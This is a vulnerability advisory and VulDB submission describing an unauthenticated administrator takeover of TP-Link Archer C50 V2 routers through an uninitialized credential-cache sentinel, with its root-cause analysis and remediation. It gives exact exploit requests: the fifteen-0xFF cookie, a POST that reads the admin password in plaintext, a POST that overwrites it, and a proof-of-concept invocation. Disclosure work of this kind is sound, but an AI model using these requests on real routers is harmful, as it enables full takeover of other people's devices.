# [CVE-TBD] TP-Link Archer C50 V2_160801 Authentication Bypass

## VulDB Submission Fields

- Vendor: TP-Link
- Product: Archer C50 (V2, US)
- Version or Commit: V2_160801 (0.8.0 Build 20160801)
- Vulnerability: Authentication Bypass (CWE-287)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A credential-cache initialization vulnerability was discovered in TP-Link Archer C50(US) V2 firmware V2_160801. The web server /usr/bin/httpd authenticates every request by comparing the value of the Cookie header "Authorization=Basic <value>" against a four-slot in-memory credential cache (DAT_00436e20); the cache is initialized at startup by FUN_004050b8 with fifteen 0xFF bytes and a NUL terminator per slot, while the cos daemon writes only slot 1 with the base64-encoded administrator credential through message 0x7EF, leaving slots 0, 2 and 3 holding the 0xFF sentinel for the lifetime of the process. A request that carries fifteen 0xFF bytes as the cookie value therefore matches the uninitialized slot through the strcmp in FUN_00405038, and the permission check FUN_00405110 authorizes the request using the 0xF7 mask assigned to every /cgi handler, so an unauthenticated attacker is treated as a valid user without knowing any password. Reproduction: send "Cookie: Authorization=Basic <15 x 0xFF>" with "Referer: http://<router-ip>/" and the body "[USER_CFG#0,0,0,0,0,0#0,0,0,0,0,0]0,0" to POST /cgi?1; the response returns adminName=admin and adminPwd=admin in plaintext, and the same cookie also authorizes POST /cgi?2, which changes the administrator password, the configuration backup and log endpoints, and the /cgi/softup and /cgi/confup upload endpoints, which accept a firmware image or configuration file without authentication. The vulnerability is exploitable from the LAN by default and from the WAN when Remote Management is enabled; because the matching state is created by httpd at startup and no request can modify slots 0, 2 or 3, parameter constraints alone are insufficient. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: Unauthenticated administrator takeover through the 0xFF credential-cache sentinel in TP-Link Archer C50 V2

## Summary

The Archer C50 V2 web management service (`/usr/bin/httpd`) keeps a four-entry credential cache
(`DAT_00436e20`, stride `0x2d`) in its `.bss`. Every HTTP request is authenticated by comparing the
value of `Cookie: Authorization=Basic <value>` against those four slots (`FUN_00405038`); the slot
index that matches is then used as the caller's identity by the permission check
`FUN_00405110`. At startup `FUN_004050b8` initializes every slot to fifteen `0xFF` bytes followed
by a NUL terminator. The configuration daemon `cos` later populates only slot 1, by sending the
base64-encoded `adminName:adminPwd` pair in message `0x7EF` to `FUN_00404f70`, and no program ever
overwrites slots 0, 2 or 3.

Because the string comparison in `FUN_00405038` accepts any value that equals a slot, an
unauthenticated request whose cookie value is exactly fifteen `0xFF` bytes matches slot 0. The
permission mask registered for every `/cgi` handler is `0xF7` (bits 0, 1 and 2 set), so
`FUN_00405110` returns 1 for index 0 and the request is served as an authenticated user. The
attacker is then able to read and write the entire configuration data model through `/cgi?1`
(`ACT_GET`) and `/cgi?2` (`ACT_SET`), download the configuration backup (`/cgi/conf.bin`) and the
system log (`/cgi/log`), and change the administrator password, which results in a full,
persistent device takeover.

## Affected Product and Firmware

- Vendor: TP-Link
- Product: Archer C50 (US) V2 (AC1200 Wireless Dual Band Router)
- Firmware tested: `V2_160801` (image file `Archer_C50v2_0.8.0_0.3_up_boot(160801)_2016-08-01_20.23.51.bin`)
- Firmware version is the latest published for the Archer C50 V2 (TP-Link download page,
  published 2016-08-01); the same file is distributed as `Archer_C50(US)_V2_160801_1472173209786e.zip`
- Firmware image SHA-256: `f3836f0d458f50d0666801926039e9c76f3a11750074996f16b9ab8e7d0ad6ea`
- Download archive SHA-256: `8fab95ae42d1451e9529045c1785e170cecc38990803dd4ddd23c10cb2c501cc`
- Root filesystem: SquashFS 4.0 (xz), extracted at image offset `0x160200`
- Architecture: MIPS32 big-endian, uClibc 0.9.33.2, kernel 3.3.8
- Vulnerable component: `/usr/bin/httpd` (stripped MIPS32 BE ELF)

## Vulnerability Details and Root Cause

The credential cache has four slots of `0x2d` bytes at `DAT_00436e20`. `FUN_004050b8` clears the
array as follows:

```
__s = &DAT_00436e20;
do {
    memset(__s, 0xff, 0xf);   /* 15 bytes of 0xFF */
    __s[0xf] = 0;             /* NUL terminator */
    __s = __s + 0x2d;
} while (__s != 0x436ed4);
```

The only writer of a real credential is `FUN_00404f70(index, user, pass)`, which base64-encodes
`user:pass` into `slot[index]`. It is called with index 1 from the message handler for message type
`0x7EF`:

```
case 0x7ef:
    FUN_00404f70(1, auStack_1e6, auStack_1d6);   /* adminName, adminPwd from cos */
```

The `cos` daemon sends that message with `rsl_sendHttpdUserCfg` (libcmm), which copies the
`USER_CFG` object (0x62 bytes) into message 0x7EF. Slots 0, 2 and 3 are never written.

The request-side authentication is:

```
/* Cookie header parsing, FUN_00405038 */
for (i = 0; i < 4; i++)
    if (strcmp(&DAT_00436e20 + i * 0x2d, cookie_value) == 0)
        request->credential_index = i;

/* Permission check, FUN_00405110 */
if (request->credential_index < 4)
    return (mask_byte >> request->credential_index) & 1;
```

The aliases registered for the CGI handlers use the mask byte at `0x4098c8`, which is `0xF7`
(bits 0, 1, 2 set), so index 0 is accepted. The request is dispatched with `userType="User"` and
full access to the data-model API that has no additional administrator check.

The `/cgi` dispatcher (`FUN_0040716c`) implements `ACT_GET=1` and `ACT_SET=2` over arbitrary data
model objects; it does not verify the caller's index beyond the permission mask. `USER_CFG`
contains `adminName` and `adminPwd` in plaintext, as returned by the observed response.

## State Dependency Analysis

- State variable: the four-entry credential cache `DAT_00436e20` (startup snapshot).
- Storage: `/usr/bin/httpd` process `.bss`; not flash, not NVRAM.
- Writer W1: `FUN_004050b8`, executed once during `http_init_main` at httpd startup; writes the
  fifteen-byte `0xFF` sentinel into all four slots.
- Writer W2: `cos`, through message `0x7EF` (`rsl_sendHttpdUserCfg` -> `FUN_00404f70`), writes
  slot 1 only (administrator credential).
- Reader R: `FUN_00405038` (cookie parse) and `FUN_00405110` (mask check), executed for every
  request.
- Read timing: T1, per request. State establishment timing: T2, httpd startup snapshot for slots
  0, 2 and 3; message-driven update for slot 1.
- Gate: the permission bit selected by the matched slot index; for all `/cgi` handlers the mask is
  `0xF7`.
- Sink: `/cgi?1` (data-model read), `/cgi?2` (data-model write), `/cgi/conf.bin`, `/cgi/log`.

The attacker cannot cause the sentinel state to be created; it is produced by httpd's own
initialization. The authentication decision at every request reads this startup state, and the
absence of a writer for slots 0, 2 and 3 keeps the `0xFF` value stable for the whole process
lifetime.

## Why Parameter Constraints Are Insufficient

Sending an arbitrary request, or a cookie with any ordinary value, does not reach the privileged
code: without the sentinel state the comparison in `FUN_00405038` fails and the request is
rejected (observed as HTTP 500 from the 401 error path). The bypass requires the request value to
equal a state that is established by `FUN_004050b8` at httpd startup and that no external interface
can write. The state is not a configuration value that the attacker can set, nor a request
parameter that influences the branch: it is the in-memory initialization content of a global
credential cache that is consumed by a different program (`cos`) only for slot 1. This is a
startup-snapshot state (S2) with no external write path for the matching slot (M1/M2).

## Required Operation Sequence

1. The device boots; `rcS` starts `cos`, which starts `/usr/bin/httpd`.
2. `http_init_main` calls `FUN_004050b8`, initializing all four credential slots to `0xFF x 15`.
3. `cos` sends message `0x7EF` with the administrator credential; `FUN_00404f70` fills slot 1;
   slots 0, 2 and 3 remain `0xFF x 15`.
4. The attacker sends an HTTP request whose `Cookie: Authorization=Basic <value>` contains
   exactly fifteen `0xFF` bytes and a valid `Referer` header.
5. `FUN_00405038` matches slot 0, `FUN_00405110` accepts mask bit 0, and the request is dispatched
   as an authenticated user.

## Counterfactual Validation

All tests were executed against the real firmware running in an isolated QEMU system emulation
(MIPS Malta) with the original `httpd` binary; the client was on the LAN (192.168.0.1 loopback
alias in the guest), `Referer: http://192.168.0.1/` was sent.

- A (no cookie, only the request): `GET /cgi/info` -> `HTTP/1.1 500 Internal Server Error`
  (the 401 authorization path is rejected; no handler is reached).
- B (state already present, then request): `GET /cgi/info` with the fifteen-byte `0xFF` cookie ->
  `HTTP/1.1 200 OK`, body `var userType="User"; ...`.
- C (wrong state value): fourteen `0xFF` bytes -> 500; sixteen `0xFF` bytes -> 500; the
  fifteen-byte value is required because the slot is terminated by a NUL at offset 15.
- D (valid administrator cookie, for comparison): `YWRtaW46YWRtaW4=` (base64 of `admin:admin`) ->
  `HTTP/1.1 200 OK`, body `var userType="Admin"; ...`.
- Read impact: `POST /cgi?1` with `[USER_CFG#0,0,0,0,0,0#0,0,0,0,0,0]0,0` and the sentinel cookie
  returns `adminName=admin` and `adminPwd=admin` in plaintext.
- Write impact: `POST /cgi?2` with
  `[USER_CFG#0,0,0,0,0,0#0,0,0,0,0,0]0,2\r\nadminName=admin\r\nadminPwd=Pwn3d!\r\n` and the
  sentinel cookie returns `[error]0`; a subsequent read shows `adminPwd=Pwn3d!`, proving that the
  administrator password can be replaced without authentication.

## Deduplication Record

- NVD keyword search for `Archer C50` (2026-11-23): nine CVEs
  (CVE-2020-9375, CVE-2022-33087, CVE-2023-0936, CVE-2023-30383, CVE-2023-31188,
  CVE-2023-32619, CVE-2024-54126, CVE-2024-54127, CVE-2025-6982). None describes an
  authentication bypass or an uninitialized credential cache; 0936/30383 are denial of service,
  31188/32619 relate to other firmware versions, 54126 is signature verification and 54127 is
  UART access.
- NVD keyword search for `TP-Link authentication bypass` (2026-11-24): 17 results, none for the
  Archer C50 V2 or for this root cause.
- VULDB: the Archer C50 entries are CVE-2024-54126, CVE-2024-54127 and the web-crash submission
  89806; no authentication bypass or credential-cache entry.
- Full Disclosure 2019-04-10 "Security Analysis of the TP-Link Archer C50 Router" (same firmware
  V2_160801): discusses cleartext HTTP Basic authentication, telnet and weak Dropbear keys; no
  authentication bypass and no credential-cache issue.
- Team repository `Zimo-666/Firm_Vuln`: no `archer_c50` or `C50-*` entry at commit
  `28820b2ef30f1422c1cce3d1a540d8ce5c83aebd`; the Archer C1200 entry is a different model,
  different firmware and different root cause (firewall reload state).
- Firmware fingerprint: image SHA-256 `f3836f0d...` and archive SHA-256 `8fab95ae...` do not
  appear in the existing repository.

## Authentication Requirements and Attack Conditions

- Default configuration: the web interface listens on TCP 80; a LAN client can reach it. The
  attacker needs no credentials.
- Remote: if "Remote Management" is enabled, the same request works from the WAN (verified through
  the QEMU user-network forward with a remote client source address).
- No user interaction is required; only a raw HTTP request with the sentinel cookie and a
  `Referer` header matching the device address.
- The bypass also works when the administrator password is set to a non-default value, because
  slot 0 is independent of slot 1 (verified after changing the password).

## Proof of Concept and Reproduction

A minimal request (replace `<router>` with the management address) is:

```
GET /cgi/info HTTP/1.0
Host: <router>
Referer: http://<router>/
Cookie: Authorization=Basic <15 x 0xFF>
```

The `poc.sh` script in this directory sends this request with the exact fifteen raw `0xFF` bytes,
prints the response, and then requests `USER_CFG` through the data-model API to demonstrate the
plaintext credential disclosure. Run it from a LAN host with `nc` available:

```
./poc.sh 192.168.0.1 80
```

Expected output:

```
HTTP/1.1 200 OK
...
var userType="User";
...
[0,0,0,0,0,0]0
adminName=admin
adminPwd=admin
```

## Observed Results and Evidence

- `GET /cgi/info` with the sentinel cookie: `HTTP/1.1 200 OK`, body
  `var userType="User"; var bSecured=0; var clientLocal=1; $.ret=0;`.
- `POST /cgi?1` with `[USER_CFG#0,0,0,0,0,0#0,0,0,0,0,0]0,0`: response contains
  `adminName=admin`, `adminPwd=admin`.
- `GET /cgi/conf.bin`: `HTTP/1.1 200 OK`, `Content-Length: 5264` (configuration backup).
- `GET /cgi/log`: `HTTP/1.1 200 OK`, `Content-Length: 3105` (system log).
- `POST /cgi?2` with the new administrator password: `[error]0`; the following read returns
  `adminPwd=Pwn3d!`.
- No cookie, an invalid cookie (`AAAA`) and fourteen/sixteen-byte `0xFF` cookies are all rejected
  with `HTTP/1.1 500 Internal Server Error`.

## Security Impact

An unauthenticated network-adjacent attacker obtains the device administrator password in
plaintext, downloads the full configuration and logs, rewrites the configuration (including the
administrator password and the Remote Management setting), and can submit firmware-upgrade and
configuration-restore uploads through /cgi/softup and /cgi/confup. Because the configuration is saved
through the normal `rdp_saveCfg` path, the changes can persist across reboots on a real device.
The result is full administrative takeover of the router: the attacker can change Wi-Fi and
firewall settings, enable remote management, and use the device as a foothold in the LAN.

## CWE and CVSS Vector

- CWE-287: Improper Authentication (primary); the underlying initialization defect is
  CWE-1188 (Insecure Default Initialization of Resource).
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8) for the default LAN attack; the same vector
  applies to the WAN when Remote Management is enabled.

## Suggested Remediation

Initialize the credential cache with random values or zero-length sentinels that cannot match a
request value, and reject any request whose credential index was not produced by a successful
authentication. Do not treat an uninitialized slot as a valid identity; in addition, enforce an
explicit administrator check for `/cgi?2` writes to `USER_CFG`.

## Disclosure Status

- Reported to the vendor: yes (team process).
- CVE: CVE-TBD.
- Public advisory: pending.
